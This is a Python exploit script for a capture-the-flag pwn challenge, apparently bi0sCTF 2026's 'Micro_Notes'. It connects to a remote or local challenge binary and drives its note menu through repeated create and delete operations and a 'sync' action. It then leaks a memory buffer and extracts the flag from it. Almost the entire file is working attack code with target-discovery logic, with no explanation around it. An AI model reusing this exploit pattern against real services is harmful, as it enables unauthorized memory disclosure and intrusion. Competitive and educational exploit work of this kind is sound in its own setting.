import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile


def parse_target():
    host = None
    port = None
    args = sys.argv[1:]
    i = 0
    while i < len(args):
        arg = args[i]
        if arg in ("--host", "-H") and i + 1 < len(args):
            host = args[i + 1]
            i += 2
            continue
        if arg in ("--port", "-p") and i + 1 < len(args):
            port = int(args[i + 1])
            i += 2
            continue
        if arg.startswith("HOST="):
            host = arg.split("=", 1)[1]
        elif arg.startswith("PORT="):
            port = int(arg.split("=", 1)[1])
        elif ":" in arg and not arg.startswith("/"):
            h, p = arg.rsplit(":", 1)
            if p.isdigit():
                host = h
                port = int(p)
        elif arg.isdigit() and host is not None and port is None:
            port = int(arg)
        elif not arg.startswith("-") and host is None and not os.path.exists(arg):
            host = arg
        i += 1

    env_pairs = [
        ("HOST", "PORT"),
        ("CTF_HOST", "CTF_PORT"),
        ("TARGET_HOST", "TARGET_PORT"),
        ("REMOTE_HOST", "REMOTE_PORT"),
        ("CHALL_HOST", "CHALL_PORT"),
        ("CHALLENGE_HOST", "CHALLENGE_PORT"),
    ]
    for hk, pk in env_pairs:
        if host is None and os.environ.get(hk):
            host = os.environ[hk]
        if port is None and os.environ.get(pk) and os.environ[pk].isdigit():
            port = int(os.environ[pk])

    for uk in ("TARGET", "URL", "REMOTE", "ADDR", "CONNECTION"):
        val = os.environ.get(uk, "")
        if val and (host is None or port is None):
            cleaned = val.replace("tcp://", "").replace("http://", "").strip("/")
            if ":" in cleaned:
                h, p = cleaned.rsplit(":", 1)
                if p.isdigit():
                    host = host or h
                    port = port or int(p)

    return host, port


def find_binary():
    here = os.path.dirname(os.path.abspath(__file__))
    candidates = [
        os.path.join(os.getcwd(), "chall"),
        os.path.join(os.getcwd(), "challenge", "chall"),
        os.path.join(here, "chall"),
        os.path.join(here, "challenge", "chall"),
        "/home/light/Workspace/CTF/bi0sctf-2026/pwn/Micro_Notes/challenge/chall",
    ]
    for env_key in ("CTF_CHALLENGE_DIR", "CHALLENGE_DIR", "CHALL_DIR"):
        d = os.environ.get(env_key, "")
        if d:
            candidates.insert(0, os.path.join(d, "challenge", "chall"))
            candidates.insert(0, os.path.join(d, "chall"))
    for arg in sys.argv[1:]:
        if os.path.isfile(arg):
            candidates.insert(0, os.path.abspath(arg))
        elif os.path.isdir(arg):
            candidates.insert(0, os.path.join(arg, "challenge", "chall"))
            candidates.insert(0, os.path.join(arg, "chall"))
    for path in candidates:
        if os.path.isfile(path):
            return os.path.abspath(path)
    return None


class StreamTube:
    def __init__(self, sock=None, proc=None):
        self.sock = sock
        self.proc = proc
        self.buf = bytearray()

    def recv_some(self):
        if self.sock is not None:
            return self.sock.recv(4096)
        return os.read(self.proc.stdout.fileno(), 4096)

    def recv_until(self, token):
        while True:
            idx = self.buf.find(token)
            if idx != -1:
                end = idx + len(token)
                out = bytes(self.buf[:end])
                del self.buf[:end]
                return out
            chunk = self.recv_some()
            if not chunk:
                raise EOFError(bytes(self.buf))
            self.buf.extend(chunk)

    def recv_exact(self, n):
        while len(self.buf) < n:
            chunk = self.recv_some()
            if not chunk:
                raise EOFError(bytes(self.buf))
            self.buf.extend(chunk)
        out = bytes(self.buf[:n])
        del self.buf[:n]
        return out

    def send_line(self, data):
        if isinstance(data, str):
            data = data.encode()
        payload = data + b"\n"
        if self.sock is not None:
            self.sock.sendall(payload)
        else:
            self.proc.stdin.write(payload)
            self.proc.stdin.flush()

    def close(self):
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
        if self.proc is not None:
            try:
                self.proc.terminate()
            except OSError:
                pass
            try:
                self.proc.wait(timeout=2)
            except Exception:
                pass


def exploit_tube(tube):
    tube.recv_until(b">>\n")
    tube.send_line(b"1")
    tube.recv_until(b"Enter index:")
    tube.send_line(b"0")
    tube.recv_until(b"Enter note:")
    tube.send_line(b"A")

    tube.recv_until(b">>\n")
    tube.send_line(b"4")
    tube.recv_until(b"Enter index:")
    tube.send_line(b"0")

    for _ in range(15):
        tube.recv_until(b">>\n")
        tube.send_line(b"1")
        tube.recv_until(b"Enter index:")
        tube.send_line(b"1")
        tube.recv_until(b"Enter note:")
        tube.send_line(b"B")

        tube.recv_until(b">>\n")
        tube.send_line(b"4")
        tube.recv_until(b"Enter index:")
        tube.send_line(b"1")

    tube.recv_until(b">>\n")
    tube.send_line(b"6")
    tube.recv_until(b"Synced to cloud.\n")

    tube.recv_until(b">>\n")
    tube.send_line(b"3")
    tube.recv_until(b"Enter index:")
    tube.send_line(b"0")
    tube.recv_until(b"content> ")
    leaked = tube.recv_exact(0x50)

    try:
        tube.recv_until(b">>\n")
        tube.send_line(b"5")
    except Exception:
        pass

    return leaked


def extract_flag(leaked):
    match = re.search(rb"bi0s(?:[Cc][Tt][Ff])?\{[^}\x00\r\n]+\}", leaked)
    if match:
        return match.group(0).decode("utf-8", errors="replace")
    clean = leaked.split(b"\x00", 1)[0].decode("utf-8", errors="replace").strip()
    if clean:
        return clean
    raise RuntimeError("No flag found in leaked buffer")


def run_remote(host, port):
    sock = socket.create_connection((host, port), timeout=10)
    sock.settimeout(10)
    tube = StreamTube(sock=sock)
    try:
        leaked = exploit_tube(tube)
        return extract_flag(leaked)
    finally:
        tube.close()


def run_local(bin_path, cwd):
    tmpdir = None
    exec_path = bin_path
    if not os.access(bin_path, os.X_OK):
        tmpdir = tempfile.mkdtemp()
        exec_path = os.path.join(tmpdir, os.path.basename(bin_path))
        shutil.copy2(bin_path, exec_path)
        os.chmod(exec_path, 0o755)
    proc = subprocess.Popen(
        [exec_path],
        cwd=cwd,
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        bufsize=0,
    )
    tube = StreamTube(proc=proc)
    try:
        leaked = exploit_tube(tube)
        return extract_flag(leaked)
    finally:
        tube.close()
        if tmpdir is not None:
            shutil.rmtree(tmpdir, ignore_errors=True)


def main():
    host, port = parse_target()
    if host is not None and port is not None:
        print(run_remote(host, port))
        return

    bin_path = find_binary()
    if bin_path is None:
        raise RuntimeError("Target binary not found")

    tried_cwds = [os.getcwd()]
    bin_dir = os.path.dirname(bin_path)
    if bin_dir not in tried_cwds:
        tried_cwds.append(bin_dir)
    parent_dir = os.path.dirname(bin_dir)
    if parent_dir not in tried_cwds:
        tried_cwds.append(parent_dir)

    last_err = None
    for cwd in tried_cwds:
        try:
            print(run_local(bin_path, cwd))
            return
        except Exception as exc:
            last_err = exc
    raise RuntimeError(f"Failed to exploit local binary: {last_err}")


if __name__ == "__main__":
    main()
